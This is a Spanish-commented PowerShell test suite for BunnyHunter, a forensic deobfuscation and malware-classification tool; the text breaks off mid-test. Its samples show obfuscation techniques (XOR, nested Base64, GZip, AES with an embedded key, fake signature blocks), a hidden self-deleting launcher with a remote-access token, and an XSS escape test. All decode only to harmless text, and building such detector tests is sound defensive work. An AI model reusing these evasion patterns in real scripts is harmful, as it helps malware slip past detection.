# Tests de BunnyHunter. Se lanzan con tests\Invoke-BunnyHunterTests.ps1
# Todos los scripts de prueba son inofensivos (solo muestran texto) y ninguno llega a ejecutarse.

function Get-B64Unicode { param([string]$t) [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($t)) }
function Get-B64Utf8 { param([string]$t) [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($t)) }
function Get-B64Gzip {
    param([string]$t)
    $m = New-Object System.IO.MemoryStream
    $g = New-Object System.IO.Compression.GZipStream($m, [System.IO.Compression.CompressionMode]::Compress)
    $b = [System.Text.Encoding]::UTF8.GetBytes($t); $g.Write($b, 0, $b.Length); $g.Dispose()
    [Convert]::ToBase64String($m.ToArray())
}
$q = [string][char]34
$bt = [string][char]96
$J = '%XKQJDHFG%'

# ------------------------------------------------------------------ Desofuscacion: cada truco debe dar el texto original
$cases = [ordered]@{
    'CMD variables basura'                = @('a.cmd', "@${J}e${J}c${J}h${J}o off`r`n${J}e${J}ch${J}o ho${J}la", 'echo hola')
    'CMD basura que se define al final'   = @('a.cmd', "%zz%e%zz%c%zz%h%zz%o hola`r`nset zz=algo", 'echo hola')
    'CMD alfabeto y %VAR:~n,m%'           = @('a.cmd', "set abc=abcdefghijklmnopqrstuvwxyz `r`n%abc:~4,1%%abc:~2,1%%abc:~7,1%%abc:~14,1%%abc:~26,1%%abc:~7,1%%abc:~-13,1%%abc:~11,1%%abc:~0,1%", 'echo hola')
    'CMD indices negativos'               = @('a.cmd', "set k=xxecho holazz`r`n%k:~2,-2%", 'echo hola')
    'CMD expansion retardada !VAR!'       = @('a.cmd', "setlocal enabledelayedexpansion`r`nset a=ec`r`nset b=ho ho`r`nset c=la`r`n!a!!b!!c!", 'echo hola')
    'CMD call set y set /a'               = @('a.cmd', "set n=3`r`nset abc=abcdefgh`r`nset /a m=n+1`r`ncall set z=%%abc:~%m%,1%%`r`n%z%cho hola", 'echo hola')
    'CMD bucle for con indices'           = @('a.cmd', "setlocal enabledelayedexpansion`r`nset s=abcdefghijklmnopqrstuvwxyz `r`nset r=`r`nfor %%i in (4 2 7 14 26 7 14 11 0) do set r=!r!!s:~%%i,1!`r`n%r%", 'echo hola')
    'CMD bloque for /l al reves'          = @('a.cmd', "setlocal enabledelayedexpansion`r`nset s=aloh ohce`r`nset r=`r`nfor /l %%i in (8,-1,0) do (`r`n  set c=!s:~%%i,1!`r`n  set r=!r!!c!`r`n)`r`n!r!", 'echo hola')
    'CMD bloques desordenados con goto'   = @('a.cmd', "goto c`r`n:b`r`nset y=o ho`r`ngoto d`r`n:c`r`nset x=ech`r`ngoto b`r`n:d`r`nset z=la`r`n%x%%y%%z%", 'echo hola')
    'CMD ramas falsas'                    = @('a.cmd', "set x=echo hola`r`nif 1==2 set x=mentira`r`nif `"a`"==`"a`" (set w=1) else (set x=mal)`r`n%x%", 'echo hola')
    'CMD acentos circunflejos'            = @('a.cmd', 'e^c^h^o h^o^l^a', 'echo hola')
    'CMD linea de comandos con /v'        = @('Proceso: cmd.exe', "cmd.exe /v:on /c ${q}set a=ec&set b=ho hola&&call echo !a!!b!${q}", 'echo hola')
    'CMD que lanza PowerShell troceado'   = @('a.cmd', "set p=powe`r`nset r=rshell`r`n%p%%r% -c `"iex (('Write-Out'+'put ho')+'la')`"", 'Write-Output hola')
    'CMD carga certutil'                  = @('a.cmd', "echo -----BEGIN CERTIFICATE----- > a.b64`r`necho $(Get-B64Utf8 'echo hola desde certutil y mas texto')>> a.b64`r`necho -----END CERTIFICATE----- >> a.b64", 'echo hola desde certutil')
    'PS [char]'                           = @('a.ps1', 'Write-Output ([char]104+[char]111+[char]108+[char]97)', "'hola'")
    'PS concatenacion'                    = @('a.ps1', "&('Wri'+'te-O'+'utput') ('ho'+'la')", "'Write-Output' 'hola'")
    'PS comillas invertidas'              = @('a.ps1', "Wr${bt}ite-${bt}Out${bt}put 'hola'", 'Write-Output')
    'PS cadena invertida'                 = @('a.ps1', "iex (-join('aloh tuptuO-etirW'[-1..-17]))", 'Write-Output hola')
    'PS operador -f'                      = @('a.ps1', "&(${q}{1}{0}${q} -f 'utput','Write-O') hola", 'Write-Output')
    'PS -replace'                         = @('a.ps1', "`$x='WriZZte-OutZZput hoZZla' -replace 'ZZ',''; iex `$x", 'Write-Output hola')
    'PS metodo con nombre troceado'       = @('a.ps1', "'abXXc'.('Re'+'place').Invoke('XX','')", "'abc'")
    'PS iex construido con $PSHOME'       = @('a.ps1', "& (`$pshome[4]+`$pshome[30]+'x') 'Write-Output hola'", "'iex' 'Write-Output hola'")
    'PS XOR en tuberia'                   = @('a.ps1', "`$k=$((@('Write-Output hola'.ToCharArray() | ForEach-Object { [int]$_ -bxor 35 })) -join ','); iex (-join(`$k|foreach{[char](`$_ -bxor 0x23)}))", 'Write-Output hola')
    'PS XOR en bucle for'                 = @('a.ps1', "`$k=[byte[]]($((@('Write-Output hola'.ToCharArray() | ForEach-Object { [int]$_ -bxor 35 })) -join ',')); for(`$i=0;`$i -lt `$k.Length;`$i++){`$k[`$i]=`$k[`$i] -bxor 35}; iex ([Text.Encoding]::ASCII.GetString(`$k))", 'Write-Output hola')
    'PS GZip en Base64'                   = @('a.ps1', "iex (New-Object IO.StreamReader((New-Object IO.Compression.GZipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('$(Get-B64Gzip 'Write-Output hola comprimido')'))),[IO.Compression.CompressionMode]::Decompress)))).ReadToEnd()", 'Write-Output hola comprimido')
    'PS Base64 anidado tres veces'        = @('Proceso: powershell.exe', "powershell.exe -nop -ec $(Get-B64Unicode "powershell -enc $(Get-B64Unicode "powershell -e $(Get-B64Unicode 'Write-Output hola-tres')")")", 'Write-Output hola-tres')
    'PS hexadecimal'                      = @('a.ps1', "`$h='$(-join('Write-Output hola hexadecimal'.ToCharArray() | ForEach-Object { '{0:x2}' -f [int]$_ }))'", 'Write-Output hola hexadecimal')
    'XOR sin clave visible'               = @('a.ps1', "`$x='$([Convert]::ToBase64String([byte[]]@([System.Text.Encoding]::ASCII.GetBytes('powershell Write-Output hola oculto') | ForEach-Object { $_ -bxor 77 })))'", 'Write-Output hola oculto')
    'VBS Chr y StrReverse'                = @('a.vbs', "x = Chr(104) & ChrW(&H6F) & Chr(100+8) & Chr(97)`r`nWScript.Echo x & StrReverse(`"odnum `")", 'hola mundo')
    'VBS Replace y Execute'               = @('a.vbs', "s = Replace(`"hZZoZZla`",`"ZZ`",`"`")`r`nExecute(`"WScript.Echo `"`"`" & s & `"`"`"`")", 'WScript.Echo "hola"')
    'JS fromCharCode, escapes y reverse'  = @('a.js', "var a=['al','oh'];WScript.Echo('\x68\x6f'+'\u006c'+'a'+String.fromCharCode(33)+'aloh'.split('').reverse().join(''));", 'hola!hola')
    'HTA con VBScript'                    = @('a.hta', "<html><script language=`"VBScript`">MsgBox Chr(104)&Chr(111)&Chr(108)&Chr(97)</script></html>", 'MsgBox "hola"')
    # Codificado con el codificador oficial de Windows a partir de: MsgBox 1
    'VBE (Script Encoder)'                = @('a.vbe', '#@~^CAAAAA==\ko$K6,FoQIAAA==^#~@', 'MsgBox 1')
}
foreach ($name in $cases.Keys) {
    $c = $cases[$name]
    Test-Case ("Desofuscar: {0}" -f $name) {
        $r = Invoke-BHScriptDeobfuscation -RawContent $c[1] -SourceIdentifier $c[0] -NoAuditLog
        Assert-Contains $r.DeobfuscatedText $c[2]
    }
}

Test-Case 'Variables basura: IsObfuscated y puntuacion minima 35' {
    $r = Invoke-BHScriptDeobfuscation -RawContent $cases['CMD variables basura'][1] -SourceIdentifier 'a.cmd' -NoAuditLog
    Assert-True $r.IsObfuscated 'IsObfuscated deberia ser True'
    Assert-True ($r.ObfuscationScore -ge 35) ("Score={0}" -f $r.ObfuscationScore)
}

Test-Case 'AES con la clave dentro del script' {
    $aes = [System.Security.Cryptography.Aes]::Create()
    $plain = [System.Text.Encoding]::UTF8.GetBytes('Write-Output hola cifrado con aes')
    $ct = $aes.CreateEncryptor().TransformFinalBlock($plain, 0, $plain.Length)
    $s = "`$a=[Security.Cryptography.Aes]::Create();`$a.Key=[Convert]::FromBase64String('$([Convert]::ToBase64String($aes.Key))');`$a.IV=[Convert]::FromBase64String('$([Convert]::ToBase64String($aes.IV))');`$d=[Convert]::FromBase64String('$([Convert]::ToBase64String($ct))');iex ([Text.Encoding]::UTF8.GetString(`$a.CreateDecryptor().TransformFinalBlock(`$d,0,`$d.Length)))"
    $r = Invoke-BHScriptDeobfuscation -RawContent $s -SourceIdentifier 'a.ps1' -NoAuditLog
    Assert-Contains $r.DeobfuscatedText 'Write-Output hola cifrado con aes'
}

# ------------------------------------------------------------------ Lo que no se puede abrir se declara, nunca se da por limpio
Test-Case 'Cifrado sin clave: queda como NO VERIFICADO' {
    $bytes = [byte[]](1..400 | ForEach-Object { ($_ * 73 + ($_ * $_) % 251) % 256 })
    $r = Invoke-BHScriptDeobfuscation -RawContent "`$d=[Convert]::FromBase64String('$([Convert]::ToBase64String($bytes))'); iex (Descifra `$d)" -SourceIdentifier 'a.ps1' -NoAuditLog
    Assert-True $r.IsObfuscated 'deberia marcarse como ofuscado'
    Assert-True (@($r.UnresolvedIndicators).Count -gt 0) 'deberia declarar contenido sin resolver'
    Assert-Contains $r.ResolutionStatus 'NO VERIFICADO'
}

Test-Case 'Bomba de expansion: termina a tiempo y lo declara' {
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $r = Invoke-BHScriptDeobfuscation -RawContent ":a`r`nset x=%x%aa%x%bb`r`ngoto a`r`nsetlocal enabledelayedexpansion`r`nset y=z`r`nfor /l %%i in (1,1,99999999) do set y=!y!!y!zz" -SourceIdentifier 'a.cmd' -BudgetSeconds 5 -NoAuditLog
    Assert-True ($sw.Elapsed.TotalSeconds -lt 15) ("tardo {0} s" -f $sw.Elapsed.TotalSeconds)
    Assert-True (@($r.UnresolvedIndicators).Count -gt 0) 'deberia declarar resolucion parcial'
}

# ------------------------------------------------------------------ Falsos positivos
$clean = @{
    'limpio.bat' = "@echo off`r`nrem copia`r`nset SRC=%USERPROFILE%\Documents`r`nset DST=D:\Copias`r`nif `"%PROCESSOR_ARCHITECTURE%`"==`"AMD64`" echo 64 bits`r`nfor %%f in (`"%SRC%\*.docx`") do copy `"%%f`" `"%DST%`"`r`nset HOY=%date:~6,4%%date:~3,2%%date:~0,2%`r`ntimeout /t 5`r`ncall :fin`r`nexit /b 0`r`n:fin`r`necho Listo %JAVA_HOME% 100%%`r`ngoto :eof"
    'limpio.ps1' = "param([string]`$Ruta)`r`n`$dir = Join-Path `$env:TEMP 'copia'`r`nforeach(`$f in Get-ChildItem `$Ruta){ Copy-Item `$f.FullName -Destination `"`$dir\`$(`$f.Name)`"; Write-Host `"Copiado `$(`$f.Name)`" }"
    'limpio.vbs' = "Dim f`r`nSet f = CreateObject(`"Scripting.FileSystemObject`")`r`nIf f.FileExists(`"C:\a.txt`") Then`r`n MsgBox `"Existe: `" & `"C:\a.txt`"`r`nEnd If"
    'limpio.js'  = "var fs=require('fs'); var n='informe'; console.log('Hola '+n+' fin'); function f(a,b){return a+b;}"
}
foreach ($k in $clean.Keys) {
    Test-Case ("Sin falso positivo: {0}" -f $k) {
        $r = Invoke-BHScriptDeobfuscation -RawContent $clean[$k] -SourceIdentifier $k -NoAuditLog
        Assert-True (-not $r.IsObfuscated) ("marcado como ofuscado: {0}" -f ($r.TechniquesDetected -join '; '))
    }
}

# ------------------------------------------------------------------ Comportamientos, rutas y clasificacion
$remoteCmd = "@${J}s${J}t${J}a${J}rt /b `"`" `"C:\Users\Jos$([char]233) P$([char]233)rez (2)\AppData\Local\app\svc.exe`" accept --token SINTETICO1234567890 --id 99`r`nping -n 5 127.0.0.1 >nul`r`n(goto) 2>nul & d${J}el `"%~f0`""
Test-Case 'Comportamientos: token remoto, autoborrado, oculto y espera' {
    $r = Invoke-BHScriptDeobfuscation -RawContent $remoteCmd -SourceIdentifier 'a.cmd' -NoAuditLog
    foreach ($code in @('REMOTE_ACCESS_TOKEN', 'SELF_DELETE', 'HIDDEN_LAUNCH', 'SANDBOX_DELAY')) { Assert-True ($r.BehaviorIndicators -contains $code) ("falta {0}" -f $code) }
    Assert-True ($r.RemoteAccessTokens -contains 'SINTETICO1234567890') 'no se extrajo el token'
}
Test-Case 'Rutas con parentesis y tildes' {
    $r = Invoke-BHScriptDeobfuscation -RawContent $remoteCmd -SourceIdentifier 'a.cmd' -NoAuditLog
    $want = "C:\Users\Jos$([char]233) P$([char]233)rez (2)\AppData\Local\app\svc.exe"
    Assert-True ($r.ExtractedPaths -contains $want) ("rutas: {0}" -f ($r.ExtractedPaths -join ' | '))
}
Test-Case 'Acceso remoto escondido puntua en Backdoor y RAT' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $Script:BHSession.Processes = @([PSCustomObject]@{ ProcessName = 'cmd.exe'; PID = 999999; CommandLine = 'cmd.exe /c start /b "" "C:\Users\Public\svc.exe" accept --token SINTETICO1234567890'; ForensicFocusInterest = $false; ExecutablePath = ''; SignatureStatus = 'Valid' })
    $null = Invoke-BHCommandLineDeobfuscation
    $sig = Get-BHObservedSignals
    Assert-True ($sig.ContainsKey('SIG_REMOTE_ACCESS_TOKEN')) ("senales: {0}" -f ($sig.Keys -join ', '))
    foreach ($cat in @(8, 30)) { Assert-True ((Get-BHCategoryAffinities -CategoryId $cat).ContainsKey('SIG_REMOTE_ACCESS_TOKEN')) "la categoria $cat no usa la senal" }
}

# ------------------------------------------------------------------ Lectura de archivos
Test-Case 'Marca UTF-16 falsa en un .bat' {
    $p = Join-Path $TestWorkDir 'bom.bat'
    [System.IO.File]::WriteAllBytes($p, [byte[]](@(0xFF, 0xFE) + [System.Text.Encoding]::ASCII.GetBytes("@echo off`r`necho hola desde un archivo con marca falsa")))
    $r = Get-BHScriptTextFromFile -FilePath $p
    Assert-True $r.FakeBom 'no se detecto la marca falsa'
    Assert-Contains $r.Text 'echo hola'
}
Test-Case 'Script inflado: se leen principio y final' {
    $p = Join-Path $TestWorkDir 'grande.cmd'
    [System.IO.File]::WriteAllText($p, ("echo inicio`r`n" + (' ' * 300000) + "`r`necho final"))
    $r = Get-BHScriptTextFromFile -FilePath $p -MaxBytes 20000
    Assert-True $r.Truncated 'deberia avisar del recorte'
    Assert-Contains $r.Text 'echo inicio'; Assert-Contains $r.Text 'echo final'
}
Test-Case 'Un JSON de navegador no acaba en DeobfuscatedScripts' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $Script:BHSession.DeobfuscatedScripts = @()
    $p = Join-Path $TestWorkDir 'Local State'
    [System.IO.File]::WriteAllText($p, ('{"os_crypt":{"encrypted_key":"' + [Convert]::ToBase64String([byte[]](1..240 | ForEach-Object { ($_ * 37) % 256 })) + '"}}'))
    $null = Get-BHFileForensicProfile -FilePath $p -EvidenceRole 'Test'
    Assert-True (@($Script:BHSession.DeobfuscatedScripts).Count -eq 0) 'se guardo un archivo que no es un script'
}

# ------------------------------------------------------------------ Redaccion
Test-Case 'Redaccion: clave de navegador' {
    $k = 'RFBBUEkBAAAA0Iyd3wEV0RGMegDAT8KX6wEAAAB'
    $r = Invoke-BHRedaction -Text ('{"os_crypt":{"audit_enabled":true,"encrypted_key":"' + $k + '"}}')
    Assert-True (-not $r.Contains($k)) $r
    Assert-Contains $r '[OCULTO]'
}
Test-Case 'Redaccion: contrasenas, correos y tarjetas' {
    $r = Invoke-BHRedaction -Text 'app.exe -p Secreta99 /pass:Clave88 password=Otra77 ana@ejemplo.com 4111 1111 1111 1111'
    foreach ($x in @('Secreta99', 'Clave88', 'Otra77', 'ana@ejemplo.com', '4111 1111')) { Assert-True (-not $r.Contains($x)) ("sigue visible {0}: {1}" -f $x, $r) }
}
Test-Case 'Redaccion: no toca puertos, hashes ni fechas; marca los tokens como IoC' {
    $h = 'A' * 32 + '0123456789ABCDEF' * 2
    $src = "nmap -p 80,443 10.0.0.1 $h 2026-12-15T19:38:52Z svchost.exe -k netsvcs -p"
    Assert-True ((Invoke-BHRedaction -Text $src) -ceq $src) (Invoke-BHRedaction -Text $src)
    Assert-Contains (Invoke-BHRedaction -Text 'svc.exe accept --token SINTETICO1234567890') 'SINTETICO1234567890 [IoC]'
}

# ------------------------------------------------------------------ Preservacion
Test-Case 'Archivo mayor que el limite: PartialPreservation' {
    New-TestSession -Json 'MockSystemState_Clean.json' -MaxMb 1
    $p = Join-Path $TestWorkDir 'inflado.dat'
    $b = New-Object byte[] 3145728
    for ($i = 0; $i -lt $b.Length; $i += 1021) { $b[$i] = [byte]($i % 251) }
    [System.IO.File]::WriteAllBytes($p, $b)
    $Script:BHSession.AnalyzedFiles = @(Get-BHFileForensicProfile -FilePath $p -EvidenceRole 'Download_Test')
    $pack = Invoke-BHEvidencePreservation
    $it = @($pack.Items)[0]
    Assert-True ($it.PreservationResult -eq 'PartialPreservation') ("resultado: {0} / {1}" -f $it.PreservationResult, $it.ErrorOrObservation)
    $parts = @($it.PreservedCopyPath -split '; ')
    Assert-True ($parts.Count -eq 3) 'faltan partes'
    Assert-True ((Get-Item -LiteralPath $parts[0]).Length -eq 2097152) 'el primer bloque no mide 2 MB'
    Assert-True ($it.OriginalSha256 -eq (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash) 'SHA-256 del original incorrecto'
}
Test-Case 'Estructura PE: secciones e importaciones' {
    $l = Get-BHPeLayout -FilePath "$env:SystemRoot\System32\cmd.exe" -IncludeImports
    Assert-True (@($l.Sections | Where-Object { $_.Name -eq '.text' }).Count -eq 1) 'falta .text'
    Assert-True (@($l.Imports).Count -ge 1) 'sin importaciones'
    Assert-True ($l.OverlayBytes -lt 1MB) ("overlay: {0}" -f $l.OverlayBytes)
}
Test-Case 'Sideloading: firmado junto a DLL sin firmar en ruta de usuario' {
    $d = Join-Path $TestWorkDir 'Downloads\app'
    $null = New-Item -Path $d -ItemType Directory -Force
    Copy-Item "$env:SystemRoot\System32\cmd.exe" (Join-Path $d 'legitimo.exe')
    Assert-True (-not (Test-BHSideloadingCandidate -FilePath (Join-Path $d 'legitimo.exe'))) 'no deberia marcarse estando solo'
    [System.IO.File]::WriteAllText((Join-Path $d 'version.dll'), 'texto inofensivo')
    Assert-True (Test-BHSideloadingCandidate -FilePath (Join-Path $d 'legitimo.exe')) 'deberia marcarse'
}

# ------------------------------------------------------------------ Informe
function New-TestReport {
    param([string]$Json, [string]$CaseProfile = 'Default')
    New-TestSession -Json $Json -CaseProfile $CaseProfile
    $null = Invoke-BHMalwareClassification
    $rep = New-BHHtmlReport -SecurePassword (Get-TestPassword)
    return [System.IO.File]::ReadAllText($rep.ReportPath)
}
function Get-Section { param([string]$Html, [int]$Id) return [regex]::Match($Html, "(?s)<section id='sec-$Id'.*?</section>").Value }

Test-Case 'Informe limpio con perfil Default: sin indicios ni puertos de perfil' {
    $h = New-TestReport -Json 'MockSystemState_Clean.json'
    Assert-True ($h -notmatch '4\.1 Indicios') 'no deberia haber indicios del usuario'
    Assert-True ((Get-Section $h 12) -match 'Puertos no habituales detectados') 'titulo de la seccion 12'
    Assert-True ((Get-Section $h 24) -notmatch '\[Perfil ') 'no deberia haber hipotesis de perfil'
}
Test-Case 'Informe limpio: ninguna categoria puntua' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $r = Invoke-BHMalwareClassification
    $bad = @($r | Where-Object { $_.CompatibilityScore -gt 0 } | ForEach-Object { "$($_.CategoryName)=$($_.CompatibilityScore)" })
    Assert-True ($bad.Count -eq 0) ($bad -join ', ')
}
Test-Case 'Perfil personalizado: recupera sus indicios, puertos e hipotesis' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $Script:BHSession.CaseProfileName = 'EjemploSintetico'
    $Script:BHSession.CaseProfile = @{
        ReportedSymptoms = @('Sintoma sintetico de prueba')
        TargetPortsTCP   = @(4455)
        Hypotheses       = @(@{ Item = 'Hipotesis sintetica de prueba'; State = 'NO VERIFICADO'; Why = 'Requiere comprobacion manual.' })
    }
    $null = Invoke-BHMalwareClassification
    $rep = New-BHHtmlReport -SecurePassword (Get-TestPassword)
    $h = [System.IO.File]::ReadAllText($rep.ReportPath)
    Assert-True ((Get-Section $h 4) -match 'Sintoma sintetico de prueba') 'faltan los indicios del perfil'
    Assert-True ((Get-Section $h 12) -match '4455') 'faltan los puertos del perfil'
    Assert-True ((Get-Section $h 24) -match 'Hipotesis sintetica de prueba') 'faltan las hipotesis del perfil'
}
Test-Case 'Seccion 25: cada puntuacion coincide con la seccion 20' {
    $h = New-TestReport -Json 'MockSystemState.json'
    $rows = @{}
    foreach ($m in [regex]::Matches((Get-Section $h 20), '(?s)<tr>\s*<td>\d+</td><td>(?<n>[^<]+)</td>(?:<td>.*?</td>){4}<td>(?<s>\d+)</td>')) { $rows[$m.Groups['n'].Value] = $m.Groups['s'].Value }
    Assert-True ($rows.Count -eq 63) ("filas leidas: {0}" -f $rows.Count)
    $c = [regex]::Matches((Get-Section $h 25), '(?:: </strong>|:</strong> |; )(?<n>[^;<>]+?) \((?<s>\d+)/100')
    Assert-True ($c.Count -ge 3) ("conclusiones leidas: {0}" -f $c.Count)
    foreach ($m in $c) { Assert-True ($rows[$m.Groups['n'].Value] -eq $m.Groups['s'].Value) ("{0}: {1} frente a {2}" -f $m.Groups['n'].Value, $m.Groups['s'].Value, $rows[$m.Groups['n'].Value]) }
}
Test-Case 'Caso sintetico hostil: detecta, resuelve y clasifica' {
    $h = New-TestReport -Json 'MockSystemState.json'
    $top = @($Script:BHSession.ClassificationResults | Where-Object { $_.CategoryId -in @(8, 30) -and $_.CompatibilityScore -gt 0 })
    Assert-True ($top.Count -eq 2) 'Backdoor y RAT deberian puntuar'
    Assert-True ((Get-Section $h 15) -match 'SINTETICO1234567890 \[IoC\]') 'el token no aparece marcado'
    Assert-True ((Get-Section $h 4) -match '<strong>2</strong> archivos sin firma') 'el resumen no cuenta los scripts ofuscados'
}
Test-Case 'Tabla de mas de 200 filas: recortada y con enlace' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $rows = 1..350 | ForEach-Object { [PSCustomObject]@{ A = "fila$_" } }
    $null = Export-BHTxtAndCsv -Data $rows -BaseName 'prueba' -DestinationDir $Script:BHSession.AcquisitionDir
    $t = ConvertTo-BHHtmlTable -Items $rows -Properties @('A') -FullDataFile 'acquisition/prueba.csv'
    Assert-True ($t -match 'fila200<' -and $t -notmatch 'fila201<') 'no se recorto en 200'
    Assert-Contains $t "href='../acquisition/prueba.csv'"
}
Test-Case 'Bitacora de 5000 eventos: el informe no pasa de 3 MB' {
    New-TestSession -Json 'MockSystemState.json'
    $null = Invoke-BHMalwareClassification
    foreach ($i in 1..5000) { Write-BHAuditEntry -Module 'test' -Function 'relleno' -ActionRequested ("Evento {0} {1}" -f $i, ('x' * 200)) -Status 'Completed' }
    $rep = New-BHHtmlReport -SecurePassword (Get-TestPassword)
    $mb = (Get-Item -LiteralPath $rep.ReportPath).Length / 1MB
    Assert-True ($mb -lt 3) ("{0:N1} MB" -f $mb)
}
Test-Case 'Observaciones y anexos: se incrustan sin poder romper la pagina' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    $Script:BHSession.TechnicianName = 'Tecnico de prueba'
    $Script:BHSession.TechnicianNotes = @([PSCustomObject]@{ TimestampUtc = '2026-01-01T00:00:00Z'; Text = '</script><script>alert(1)</script> con tilde: ' + [char]243 })
    $n = Join-Path $TestWorkDir 'nmap.txt'; [System.IO.File]::WriteAllText($n, 'Nmap scan report for 192.0.2.10')
    $x = Join-Path $TestWorkDir 'muestra.exe'; [System.IO.File]::WriteAllText($x, 'MZ texto inofensivo')
    Assert-True (Add-BHAnnex -FilePath $n) 'no se copio el anexo'
    $null = Add-BHAnnex -FilePath $x
    $sec = New-BHTechnicianSectionHtml
    $json = [regex]::Match($sec, "(?s)id='bh-tech-data'>(.*?)</script>").Groups[1].Value
    $d = $json | ConvertFrom-Json
    Assert-True ($d.technician -eq 'Tecnico de prueba') 'falta el tecnico'
    Assert-True (@($d.notes)[0].text.StartsWith('</script>')) 'la nota no se conserva integra'
    $an = @($d.annexes | Where-Object { $_.name -eq 'nmap.txt' })[0]
    Assert-True ([System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($an.data)) -match '192\.0\.2\.10') 'contenido del anexo'
    Assert-True (@($d.annexes | Where-Object { $_.name -eq 'muestra.exe' })[0].data -eq '') 'un ejecutable no debe incrustarse'
}

Test-Case 'Bloque de firma falso: la carga escondida se descubre' {
    $p = Get-B64Utf8 'Write-Output hola escondido en una firma falsa'
    $r = Invoke-BHScriptDeobfuscation -RawContent ("Write-Output 1`r`n# SIG # Begin signature block`r`n# $p`r`n# SIG # End signature block") -SourceIdentifier 'a.ps1' -NoAuditLog
    Assert-Contains $r.DeobfuscatedText 'hola escondido en una firma falsa'
    Assert-True $r.IsObfuscated 'deberia marcarse'
}
Test-Case 'Firma real de Microsoft: no se confunde con una carga' {
    $f = @(Get-ChildItem "$env:SystemRoot\System32\WindowsPowerShell\v1.0\Modules" -Recurse -File -Include *.ps1, *.psm1 | Where-Object { $_.Length -lt 60kb -and (Select-String -LiteralPath $_.FullName -Pattern 'Begin signature block' -Quiet) } | Select-Object -First 1)
    if ($f.Count -eq 1) {
        $r = Invoke-BHScriptDeobfuscation -RawContent (Get-BHScriptTextFromFile -FilePath $f[0].FullName).Text -SourceIdentifier $f[0].FullName -NoAuditLog
        Assert-True (-not $r.IsObfuscated) ($r.TechniquesDetected -join '; ')
    }
}
Test-Case 'Comprobacion de rutas tolerante' {
    New-TestSession -Json 'MockSystemState_Clean.json'
    Assert-True (-not (Test-BHPath -LiteralPath 'Z:\no\existe')) 'ruta inexistente'
    Assert-True (Test-BHPath -LiteralPath $env:SystemRoot -PathType Container) 'ruta existente'
}

Test-Case 'Codigo en ASCII: PowerShell 5.1 rompe las tildes sin BOM' {
    $bad = @(Get-ChildItem -Path (Join-Path $TestProjectRoot 'src'), (Join-Path $TestProjectRoot 'config') -Recurse -File -Include *.ps1, *.psd1 | Where-Object { [System.IO.File]::ReadAllText($_.FullName) -match '[^\x00-\x7F]' } | ForEach-Object { $_.Name })
    Assert-True ($bad.Count -eq 0) ($bad -join ', ')
}

# ------------------------------------------------------------------ Seguridad de funcionamiento
Test-Case 'Modo sintetico sin datos: se detiene en vez de leer el equipo real' {
    $threw = $false
    try { New-TestSession -Json 'no_existe.json' } catch { $threw = $true }
    Assert-True $threw 'deberia haberse detenido'
}
Test-Case '-NoPreservation: no se crea ningun ZIP' {
    New-TestSession -Json 'MockSystemState.json' -NoPreservation
    $null = Invoke-BunnyHunterMenuOption -Selection 'AUTO' -ReportSecurePassword (Get-TestPassword)
    Assert-True ($null -eq $Script:BHSession.LastPreservationPack) 'se preservaron evidencias'
    Assert-True (Test-Path -LiteralPath $Script:BHSession.LastHtmlReportPath) 'AUTO no genero el informe'
    $fails = @(Get-BHAuditEntries | Where-Object { $_.Status -eq 'Failed' } | ForEach-Object { $_.ErrorMessage })
    Assert-True ($fails.Count -eq 0) ($fails -join ' | ')
}

# ------------------------------------------------------------------ Catalogo y motor de errores (BH-XXXX)
Test-Case 'Catalogo de errores: paridad total entre ErrorCatalog.psd1, ERRORS.md y codigo' {
    $cat = Get-BHErrorCatalog -ForceReload
    Assert-True (-not $Script:BHErrorCatalogLoadFailed) 'no se cargo config\ErrorCatalog.psd1'
    Assert-True ($cat.Count -ge 90) ("codigos cargados: {0}" -f $cat.Count)
    foreach ($k in $cat.Keys) {
        $e = $cat[$k]
        foreach ($field in @('Category', 'Severity', 'Title', 'Message', 'Action')) {
            Assert-True ($e.ContainsKey($field) -and -not [string]::IsNullOrWhiteSpace([string]$e[$field])) ("falta {0} en {1}" -f $field, $k)
        }
    }
    $docText = [System.IO.File]::ReadAllText((Join-Path $TestProjectRoot 'ERRORS.md'))
    $docCodes = @([regex]::Matches($docText, '(?m)^### (BH-\d{4})\r?$') | ForEach-Object { $_.Groups[1].Value })
    $missingInDoc = @($cat.Keys | Where-Object { $docCodes -notcontains $_ })
    $extraInDoc   = @($docCodes | Where-Object { -not $cat.ContainsKey($_) })
    Assert-True ($missingInDoc.Count -eq 0) ("faltan en ERRORS.md: {0}" -f ($missingInDoc -join ', '))
    Assert-True ($extraInDoc.Count -eq 0) ("sobran en ERRORS.md: {0}" -f ($extraInDoc -join ', '))

    # Ningun codigo BH-XXXX referenciado en codigo puede estar fuera de ErrorCatalog.psd1
    $codeFiles = @((Get-Item -LiteralPath (Join-Path $TestProjectRoot 'BunnyHunter.ps1'))) + @(Get-ChildItem -Path (Join-Path $TestProjectRoot 'src') -Recurse -File -Filter '*.ps1')
    $unknownRefs = New-Object System.Collections.Generic.List[string]
    foreach ($cf in $codeFiles) {
        $txt = [System.IO.File]::ReadAllText($cf.FullName)
        foreach ($m in [regex]::Matches($txt, '\bBH-\d{4}\b')) {
            if (-not $cat.ContainsKey($m.Value)) { $unknownRefs.Add(("{0}:{1}" -f $cf.Name, $m.Value)) }
        }
    }
    Assert-True ($unknownRefs.Count -eq 0) ("codigos inexistentes en codigo: {0}" -f ($unknownRefs -join ', '))
}

Test-Case 'Motor de errores: clasificacion de excepciones y ActionPreferenceStopException' {
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.UnauthorizedAccessException('Access is denied'))) -eq 'BH-1302') 'Unauthorized General'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.UnauthorizedAccessException('Access is denied')) -Domain 'Registry') -eq 'BH-1408') 'Unauthorized Registry'
    Assert-True ((Resolve-BHExceptionCode -ErrorObject (New-Object System.UnauthorizedAccessException('Access is denied')) -Domain 'Defender') -eq 'BH-1504') 'Unauthorized Defender'
